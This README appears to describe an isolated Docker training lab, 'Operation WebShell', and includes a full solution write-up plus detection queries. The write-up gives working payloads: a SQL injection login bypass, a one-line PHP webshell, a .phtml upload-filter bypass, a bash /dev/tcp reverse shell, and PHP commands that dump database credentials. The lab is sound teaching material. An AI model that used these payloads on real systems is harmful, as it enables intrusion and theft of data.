# CyberRange Lab — "Operation WebShell"

> Educational offensive-security lab  
> Level: Beginner+ | Duration: 2-3h | Stack: Docker

---

## Architecture

```
Docker network: cyberlab_net (172.28.0.0/24)

┌─────────────────────┐        ┌──────────────────────────┐
│  ATTACKER           │        │  TARGET (webserver)      │
│  kali-rolling       │──────▶ │  172.28.0.10             │
│  172.28.0.99        │        │                          │
│                     │        │  Apache 2.4 + PHP 7.4    │
│  nmap, curl,        │        │  Vulnerable web app      │
│  sqlmap, netcat     │        │  /uploads/ executable    │
└─────────────────────┘        └────────────┬─────────────┘
                                            │
                               ┌────────────▼─────────────┐
                               │  DATABASE                │
                               │  172.28.0.11             │
                               │                          │
                               │  MySQL 5.7               │
                               │  Sensitive data          │
                               └──────────────────────────┘

Ports exposed on the host:
  8080 → webserver:80   (vulnerable app)
  3306 → db:3306        (MySQL)
```

| Container         | IP           | Host port | Role                        |
|-------------------|--------------|-----------|-----------------------------|
| cyberlab-web      | 172.28.0.10  | 8080      | Vulnerable web server       |
| cyberlab-db       | 172.28.0.11  | 3306      | MySQL database with data    |
| cyberlab-attacker | 172.28.0.99  | —         | Attacker machine (Kali)     |

---

## Deployment

```bash
# Start the lab
docker compose up -d --build

# Reach the target (browser)
# http://localhost:8080

# Open a shell in the attacker container
docker exec -it cyberlab-attacker bash

# Stop the lab
docker compose down -v
```

> **Note:** MySQL takes ~15 seconds to initialize. If the login returns
> "Connection error", wait a few seconds and try again.

---

## Implemented vulnerabilities

| # | Page | Vulnerability | OWASP |
|---|------|---------------|-------|
| 1 | `login.php` | SQL injection (direct concatenation) | A03:Injection |
| 2 | `upload.php` | Incomplete extension blacklist (`.phtml` not filtered) | A05:Misconfiguration |
| 3 | `/uploads/` | PHP enabled in the upload directory | A05:Misconfiguration |
| 4 | `login.php` | SQL query exposed in an HTML comment (DEBUG) | A05:Misconfiguration |
| 5 | Env vars | DB credentials readable in environment variables | A02:Cryptographic Failures |
| 6 | Database | Plaintext passwords, sensitive data without encryption | A02:Cryptographic Failures |

---

## Attack scenario (hints)

### Goal
Get command execution on the server, then exfiltrate the sensitive credentials stored in the database.

### Phase 1 — Reconnaissance
- Scan port 80 with `nmap -sV`
- Inspect the HTTP headers (`curl -I`)
- Explore the application manually
- **View the source** of each page (hidden hints?)

### Phase 2 — SQL injection
- Is the login form protected against injection?
- Try a single `'` in the username field
- Inspect the HTML response (DEBUG comment?)
- Goal: log in as admin without knowing the password

### Phase 3 — Webshell upload
- Does the `/upload.php` page really validate the file type?
- Create a minimal PHP file: `<?php system($_GET["cmd"]); ?>`
- Direct `.php` upload is blocked — which extension does Apache also run as PHP?
- Check execution with `?cmd=id`

### Phase 4 — Reverse shell
- Open a listener `nc -lvnp 4444` on the attacker machine
- Trigger a reverse shell through the webshell
- Bash command: `bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1`

### Phase 5 — Post-exploitation
- List the process environment variables (`env`)
- Connect to MySQL through PHP or the mysql CLI
- Exfiltrate the `users` and `documents` tables

---

## Full writeup

<details>
<summary>⚠️ Detailed solution — do not open before trying</summary>

### Phase 1 — Reconnaissance

```bash
# From the attacker container
nmap -sV -p 80 172.28.0.10
# → Apache/2.4.54 (Debian)

curl -I http://172.28.0.10
# → X-Powered-By: PHP/7.4.33

# Source of index.php
curl -s http://172.28.0.10 | grep "<!--"
# → <!-- TODO: remove the test accounts before going to production -->
```

### Phase 2 — SQL injection

```bash
curl -s -X POST http://172.28.0.10/login.php \
  --data-urlencode "username=' OR '1'='1' #" \
  --data-urlencode "password=x" | grep -E "DEBUG|alert-"
```

Resulting SQL query:
```sql
SELECT * FROM users WHERE username = '' OR '1'='1' #' AND password = 'x'
-- The # comments out the password condition → first user returned = admin
```

**Result:** successful login as `admin (role: admin)`

#### Automating with sqlmap
```bash
sqlmap -u "http://172.28.0.10/login.php" \
       --data="username=admin&password=test" \
       --dbms=mysql --dump --batch
```

### Phase 3 — Webshell upload

```bash
# Create the webshell
echo '<?php system($_GET["cmd"]); ?>' > /tmp/shell.php

# .php is blocked → try .phtml (missing from the blacklist)
cp /tmp/shell.php /tmp/shell.phtml

curl -s -X POST http://172.28.0.10/upload.php \
  -F "document=@/tmp/shell.phtml" | grep "alert-"
# → alert-success: file uploaded

# Test execution
curl "http://172.28.0.10/uploads/shell.phtml?cmd=id"
# → uid=33(www-data) gid=33(www-data)
```

**Why `.phtml` works:**  
The PHP blacklist checks `['php','php3','php4','exe','sh','bat','cmd']` — `.phtml` is not in it.  
Apache is configured to run `.phtml` as PHP through `SetHandler application/x-httpd-php`.

### Phase 4 — Reverse shell

```bash
# Terminal 1 — listener
nc -lvnp 4444

# Terminal 2 — trigger
curl -G "http://172.28.0.10/uploads/shell.phtml" \
  --data-urlencode "cmd=bash -c 'bash -i >& /dev/tcp/172.28.0.99/4444 0>&1'"
```

Shell obtained: `www-data@webserver:/var/www/html/uploads$`

### Phase 5 — Post-exploitation

```bash
# Environment variables → DB credentials
env | grep DB_
# DB_HOST=172.28.0.11
# DB_USER=webapp
# DB_PASS=webapp123
# DB_NAME=labdb

# Exfiltration through PHP (no mysql CLI on the web server)
php -r "
\$c = new mysqli('172.28.0.11','webapp','webapp123','labdb');
\$r = \$c->query('SELECT * FROM documents');
while(\$row = \$r->fetch_assoc()){ echo implode(' | ',\$row).PHP_EOL; }
"
```

**Exfiltrated data (fictitious lab values):**
```
SSH access → srv-prod-01 : root / Str0ngP@ss2024
             srv-backup  : backup / backup123
VPN access → vpnuser / VpnC0rp!2024
```

#### Going further — MySQL root account
```bash
php -r "
\$c = new mysqli('172.28.0.11','root','r00tpassword','');
\$r = \$c->query(\"SELECT LOAD_FILE('/etc/passwd')\");
\$row = \$r->fetch_row();
echo \$row[0];
"
```

</details>

---

## Skills developed

| Area | Skills |
|---------|-------------|
| Network | Nmap scan, service fingerprinting, reading HTTP headers |
| Web | Manual SQL injection, upload filter bypass, PHP webshell |
| Linux | Environment variables, Bash reverse shell, living off the land |
| Databases | MySQL queries, data exfiltration through PHP |
| Tools | nmap, curl, netcat, sqlmap, mysql CLI |
| Concepts | OWASP Top 10, offensive kill chain, blacklist vs whitelist |

---

## Bonus — Blue Team / Detection

### Watch the Apache logs in real time

```bash
# From the host
docker exec cyberlab-web tail -f /var/log/apache2/access.log
```

### Attack patterns to detect

```bash
# SQL injection in the logs
docker exec cyberlab-web grep -iE "OR.*1.*=.*1|UNION|SELECT" /var/log/apache2/access.log

# Suspicious file uploads
docker exec cyberlab-web grep -E "POST.*upload" /var/log/apache2/access.log

# Webshell execution
docker exec cyberlab-web grep -E "\.phtml|\.php5|cmd=|system\(" /var/log/apache2/access.log
```

### Adding Splunk (optional)

Add to `docker-compose.yml`:
```yaml
splunk:
  image: splunk/splunk:latest
  environment:
    SPLUNK_START_ARGS: --accept-license
    SPLUNK_PASSWORD: "test"
  ports:
    - "8000:8000"
  volumes:
    - splunk-data:/opt/splunk/var
```

Access: http://localhost:8000 — `admin / Splunk123!`

Useful SPL queries:
```spl
# Detect SQL injections
index=main | search uri_query="*OR*1*=*1*" OR uri_query="*UNION*"

# Detect webshell execution
index=main | search uri_path="*/uploads/*.phtml*" OR uri_path="*/uploads/*.php*"

# Timeline of an attack
index=main | timechart count by uri_path
```

---

## File structure

```
cyberlab/
├── docker-compose.yml
├── README.md
├── db/
│   └── init.sql              ← Schema + sensitive data
└── webserver/
    ├── Dockerfile
    ├── conf/
    │   └── apache.conf       ← PHP enabled in /uploads (vulnerable)
    └── app/
        ├── index.php         ← Home page (hint in an HTML comment)
        ├── login.php         ← SQLi form + visible debug query
        ├── upload.php        ← Upload with incomplete blacklist
        └── uploads/          ← Executable upload directory
```

---

> ⚠️ **Strictly educational use.**  
> This lab is designed for an isolated environment. Never reproduce these
> techniques on systems without explicit written authorization.
